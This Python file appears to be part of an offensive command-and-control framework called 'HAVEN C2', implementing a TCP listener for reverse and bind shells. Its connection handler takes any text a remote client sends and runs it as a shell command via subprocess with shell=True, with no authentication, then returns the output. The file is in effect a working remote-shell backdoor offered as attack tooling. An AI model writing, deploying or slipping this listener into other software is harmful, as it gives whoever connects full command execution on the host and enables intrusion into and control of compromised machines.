"""
TCP Listener — Raw TCP reverse/bind shell
"""

import asyncio
import logging
import time
import json
from typing import Optional, Dict, Any

from core.server import manager, crypto, C2Profile


class TCPListener:
    """Raw TCP listener for reverse/bind shells"""
    
    def __init__(
        self,
        name: str,
        host: str = "0.0.0.0",
        port: int = 4444,
        profile: Optional[C2Profile] = None,
        bind_only: bool = False
    ):
        self.name = name
        self.host = host
        self.port = port
        self.profile = profile or C2Profile()
        self.bind_only = bind_only
        self.running = False
        self._server: Optional[asyncio.Server] = None
        self._connections: Dict[str, asyncio.StreamWriter] = {}
    
    async def start(self):
        """Start TCP listener"""
        self.running = True
        self._server = await asyncio.start_server(
            self._handle_connection,
            self.host,
            self.port
        )
        logging.info(f"[+] TCP listener '{self.name}' on {self.host}:{self.port}")
    
    async def _handle_connection(self, reader: asyncio.StreamReader, writer: asyncio.StreamWriter):
        """Handle incoming TCP connection"""
        addr = writer.get_extra_info('peername')
        logging.info(f"TCP connection from {addr}")
        
        try:
            # Send banner
            writer.write(b"HAVEN C2\r\n")
            await writer.drain()
            
            # Read data
            while self.running:
                try:
                    data = await asyncio.wait_for(reader.read(4096), timeout=60)
                    if not data:
                        break
                    
                    # Process command
                    cmd = data.decode().strip()
                    if cmd:
                        # Execute command (in production, route through beacon)
                        result = self._execute_cmd(cmd)
                        writer.write(result.encode())
                        await writer.drain()
                except asyncio.TimeoutError:
                    # Keep alive
                    continue
                except Exception as e:
                    logging.error(f"TCP error: {e}")
                    break
                    
        except Exception as e:
            logging.error(f"TCP connection error: {e}")
        finally:
            writer.close()
            await writer.wait_closed()
            logging.info(f"TCP connection from {addr} closed")
    
    def _execute_cmd(self, cmd: str) -> str:
        """Execute a command (simplified)"""
        import subprocess
        try:
            result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
            return result.decode()
        except subprocess.TimeoutExpired:
            return "Command timed out\n"
        except Exception as e:
            return f"Error: {e}\n"
    
    async def stop(self):
        """Stop TCP listener"""
        self.running = False
        if self._server:
            self._server.close()
            await self._server.wait_closed()
        logging.info(f"[-] TCP listener '{self.name}' stopped")
    
    def is_running(self) -> bool:
        return self.running
    
    def get_info(self) -> Dict[str, Any]:
        return {
            "name": self.name,
            "protocol": "tcp",
            "host": self.host,
            "port": self.port,
            "running": self.running,
            "bind_only": self.bind_only
        }
